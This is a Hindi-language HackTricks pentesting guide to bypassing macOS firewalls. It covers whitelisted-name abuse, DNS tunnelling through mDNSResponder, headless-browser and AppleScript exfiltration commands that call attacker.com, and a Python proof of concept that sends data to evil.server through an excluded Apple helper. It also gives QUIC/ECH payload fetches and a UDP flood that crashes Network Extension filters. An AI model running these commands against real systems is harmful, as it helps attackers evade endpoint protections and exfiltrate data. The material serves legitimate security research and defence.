# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>macOS फ़ायरवॉल को बायपास करना

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>पाई गई तकनीकें

कुछ macOS फ़ायरवॉल ऐप्स में निम्नलिखित तकनीकें काम करती हुई पाई गईं।

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>श्वेतसूची में शामिल नामों का दुरुपयोग

- उदाहरण के लिए, मैलवेयर को जाने-माने macOS प्रोसेस के नाम देना, जैसे **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>कृत्रिम क्लिक

- यदि फ़ायरवॉल उपयोगकर्ता से अनुमति माँगता है, तो मैलवेयर से **अनुमति दें पर क्लिक** करवाएँ

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Apple द्वारा हस्ताक्षरित बाइनरी का उपयोग करें**

- जैसे **`curl`**, और **`whois`** जैसे अन्य भी

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>जाने-माने Apple डोमेन

फ़ायरवॉल जाने-माने Apple डोमेन, जैसे **`apple.com`** या **`icloud.com`** से कनेक्शन की अनुमति दे सकता है। और iCloud का इस्तेमाल C2 के रूप में किया जा सकता है।

### <span class="translation-source-anchor" id="generic-bypass"></span>सामान्य बायपास

फ़ायरवॉल को बायपास करने के लिए आज़माने के कुछ विचार

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>अनुमत ट्रैफ़िक की जाँच करें

अनुमत ट्रैफ़िक की जानकारी से आपको उन डोमेन की पहचान करने में मदद मिलेगी जो संभावित रूप से श्वेतसूची में हैं, या उन एप्लिकेशनों की जो उन तक पहुँच सकते हैं

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>DNS का दुरुपयोग

macOS पर कोई प्रक्रिया DNS सर्वर से स्वयं **बात नहीं** करती। नाम का समाधान **XPC** के माध्यम से **`mDNSResponder`** (`/usr/sbin/mDNSResponder`) द्वारा कराया जाता है। यह Apple द्वारा हस्ताक्षरित सिस्टम डेमॉन है, इसलिए मशीन पर हर लुकअप का ट्रैफ़िक उस प्रक्रिया के बजाय होस्ट से **`mDNSResponder` की ओर से** बाहर जाता है जिसने इसकी माँग की थी। इसलिए फ़ायरवॉल आम तौर पर इस डेमन पर बिना शर्त भरोसा करते हैं—इसे रोकने से पूरे सिस्टम में नाम का समाधान बाधित हो जाएगा।<sup>[[1]](#references)</sup>

इससे DNS ऐसा चैनल बन जाता है जो फ़ायरवॉल द्वारा मैलवेयर के अपने सॉकेट ब्लॉक करने पर भी खुला रहता है:<sup>[[1]](#references)</sup>

1. मैलवेयर `evil.com` से कनेक्ट करने की कोशिश करता है। उसके **अपने** आउटबाउंड कनेक्शन की फ़ायरवॉल जाँच करता है और उसे **ब्लॉक कर देता है**।
2. इसके बजाय, मैलवेयर XPC के ज़रिए `mDNSResponder` से `evil.com` का **समाधान करने** को कहता है।
3. फ़ायरवॉल परिणामी क्वेरी की जाँच करता है, देखता है कि उसका स्रोत Apple द्वारा हस्ताक्षरित विश्वसनीय रिज़ॉल्वर है, और **इसे अनुमति देता है**।
4. क्वेरी DNS सर्वर तक पहुँचती है—और यदि हमलावर `evil.com` के लिए आधिकारिक सर्वर चलाता है, तो संचार के दोनों सिरों पर उसका नियंत्रण होता है।

चूँकि हमलावर उस ज़ोन का मालिक है, इसलिए किसी “कनेक्शन” की कभी ज़रूरत नहीं होती: डेटा **पूछे गए लेबलों** (जैसे `<encoded-chunk>.evil.com`) के भीतर छिपाकर बाहर भेजा जाता है और कमांड **जवाब रिकॉर्ड** (TXT, A, CNAME…) के भीतर वापस आते हैं। यह पूरी तरह से श्वेतसूची में शामिल प्रक्रिया के ज़रिए किया जाने वाला पारंपरिक DNS टनलिंग है।

कोई भी अप्रिविलेज्ड प्रक्रिया डेमॉन को सीधे चला सकती है, जो यह पुष्टि करने का आसान तरीका है कि रास्ता खुला है:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>ब्राउज़र ऐप्स के ज़रिए

- **ओएस्क्रिप्ट**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- गूगल क्रोम

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- फ़ायरफ़ॉक्स

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- सफारी

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>प्रक्रियाओं में इंजेक्शन के ज़रिए

अगर आप किसी ऐसे **प्रक्रिया में कोड इंजेक्ट कर सकते हैं** जिसे किसी भी सर्वर से कनेक्ट करने की अनुमति है, तो आप फ़ायरवॉल सुरक्षा को बायपास कर सकते हैं:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>macOS फ़ायरवॉल बायपास की हालिया कमज़ोरियाँ (2023-2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>वेब सामग्री फ़िल्टर (Screen Time) को बायपास करना – **CVE-2024-44206**
जुलाई 2024 में Apple ने Safari/WebKit में एक गंभीर बग को ठीक किया, जिसने Screen Time के अभिभावकीय नियंत्रणों द्वारा उपयोग किए जाने वाले सिस्टम-व्यापी “वेब सामग्री फ़िल्टर” को तोड़ दिया।
एक विशेष रूप से तैयार किया गया URI (उदाहरण के लिए, दोहरी URL-एन्कोडिंग वाले “://” के साथ) को Screen Time ACL पहचान नहीं पाता, लेकिन WebKit इसे स्वीकार कर लेता है, इसलिए अनुरोध बिना फ़िल्टर हुए बाहर भेज दिया जाता है। इसलिए, कोई भी ऐसी प्रक्रिया जो URL खोल सकती है (सैंडबॉक्स में चलने वाला या अहस्ताक्षरित कोड भी), उन डोमेन तक पहुँच सकती है जिन्हें उपयोगकर्ता या MDM प्रोफ़ाइल ने स्पष्ट रूप से ब्लॉक किया है।<sup>[[2]](#references)</sup>

व्यावहारिक परीक्षण (पैच न किए गए सिस्टम पर):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>शुरुआती macOS 14 “Sonoma” में Packet Filter (PF) नियमों के क्रम से जुड़ा बग
macOS 14 के बीटा चक्र के दौरान Apple ने **`pfctl`** के आसपास के यूज़रस्पेस रैपर में एक रिग्रेशन पेश किया।
 `quick` कीवर्ड के साथ जोड़े गए नियमों (जिनका उपयोग कई VPN किल-स्विच करते हैं) को चुपचाप अनदेखा कर दिया गया, जिससे VPN/फ़ायरवॉल GUI में *ब्लॉक किया गया* दिखने पर भी ट्रैफ़िक लीक होता रहा। कई VPN विक्रेताओं ने इस बग की पुष्टि की और इसे RC 2 (बिल्ड 23A344) में ठीक किया गया।<sup>[[6]](#references)</sup>

लीक की त्वरित जाँच:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Apple द्वारा हस्ताक्षरित हेल्पर सेवाओं का दुरुपयोग (पुराना – macOS 11.2 से पहले)
macOS 11.2 से पहले, **`ContentFilterExclusionList`** ने लगभग 50 Apple बाइनरी—जैसे **`nsurlsessiond`**—और App Store को Network Extension फ़्रेमवर्क से लागू सभी सॉकेट-फ़िल्टर फ़ायरवॉल (LuLu, Little Snitch आदि) को बायपास करने की अनुमति दी।
मैलवेयर आसानी से किसी अपवर्जित प्रक्रिया को शुरू कर सकता था—या उसमें कोड इंजेक्ट कर सकता था—और पहले से अनुमत सॉकेट के ज़रिए अपना ट्रैफ़िक टनल कर सकता था। Apple ने macOS 11.2 में अपवर्जन सूची पूरी तरह हटा दी, लेकिन जिन सिस्टमों को अपग्रेड नहीं किया जा सकता, उन पर यह तकनीक अब भी प्रासंगिक है।<sup>[[3]](#references)</sup>

कॉन्सेप्ट के प्रमाण का उदाहरण (11.2 से पहले):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>नेटवर्क एक्सटेंशन डोमेन फ़िल्टर से बचने के लिए QUIC/ECH (macOS 12+)
NEFilter Packet/Data Providers, TLS ClientHello SNI/ALPN के आधार पर काम करते हैं। **QUIC पर HTTP/3 (UDP/443)** और **Encrypted Client Hello (ECH)** के साथ SNI एन्क्रिप्टेड रहता है, NetExt फ़्लो को पार्स नहीं कर सकता, और होस्टनाम नियम अक्सर फ़ेल-ओपन हो जाते हैं, जिससे मैलवेयर DNS को छुए बिना अवरुद्ध डोमेन तक पहुँच सकता है।<sup>[[5]](#references)</sup>

न्यूनतम PoC:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

अगर QUIC/ECH अभी भी सक्षम है, तो होस्टनाम फ़िल्टर से बचने का यह आसान तरीका है।

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>macOS 15 “Sequoia” Network Extension की अस्थिरता (2024–2025)
शुरुआती 15.0/15.1 बिल्ड तृतीय-पक्ष **Network Extension** फ़िल्टर (LuLu, Little Snitch, Defender, SentinelOne आदि) को क्रैश कर देते हैं। फ़िल्टर के रीस्टार्ट होने पर macOS उसके फ़्लो नियम हटा देता है और कई उत्पाद फ़ेल-ओपन हो जाते हैं। फ़िल्टर पर हज़ारों छोटे UDP फ़्लो का बाढ़-जैसा दबाव डालने (या QUIC/ECH को बाध्य करने) से बार-बार क्रैश हो सकता है और C2/डेटा-निकासी के लिए एक अवसर बन सकता है, जबकि GUI अब भी दावा करता है कि फ़ायरवॉल चल रहा है।<sup>[[4]](#references)</sup>

त्वरित पुनरुत्पादन (सुरक्षित लैब मशीन):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>आधुनिक macOS के लिए टूलिंग सुझाव

1. GUI फ़ायरवॉल द्वारा बनाए गए मौजूदा PF नियमों की जाँच करें:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. उन बाइनरी की सूची बनाएँ जिनके पास पहले से *आउटगोइंग-नेटवर्क* एंटाइटलमेंट है (दूसरे प्रोग्राम के साथ इसका लाभ उठाने के लिए उपयोगी):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. प्रोग्रामेटिक तरीके से Objective-C/Swift में अपना Network Extension कंटेंट फ़िल्टर रजिस्टर करें।  
   एक न्यूनतम रूटलेस PoC, जो पैकेट को लोकल सॉकेट पर फ़ॉरवर्ड करता है, Patrick Wardle के **LuLu** सोर्स कोड में उपलब्ध है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [DEF CON 26 - Patrick Wardle - Fire & Ice: macOS फ़ायरवॉल बनाना और तोड़ना](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Apple वेब कंटेंट फ़िल्टर बायपास से अवरुद्ध कंटेंट तक अप्रतिबंधित पहुँच मिलती है (CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple ने macOS का वह फ़ीचर हटा दिया जो ऐप्स को फ़ायरवॉल सुरक्षा को बायपास करने देता था - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [macOS Sequoia अपडेट के बाद साइबर सुरक्षा उत्पाद ठप - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [खराब साइटों से macOS कनेक्शन रोकने के लिए नेटवर्क सुरक्षा का उपयोग करें - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [macOS 14 Sonoma फ़ायरवॉल बग ठीक किया गया! - Mullvad VPN Blog](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
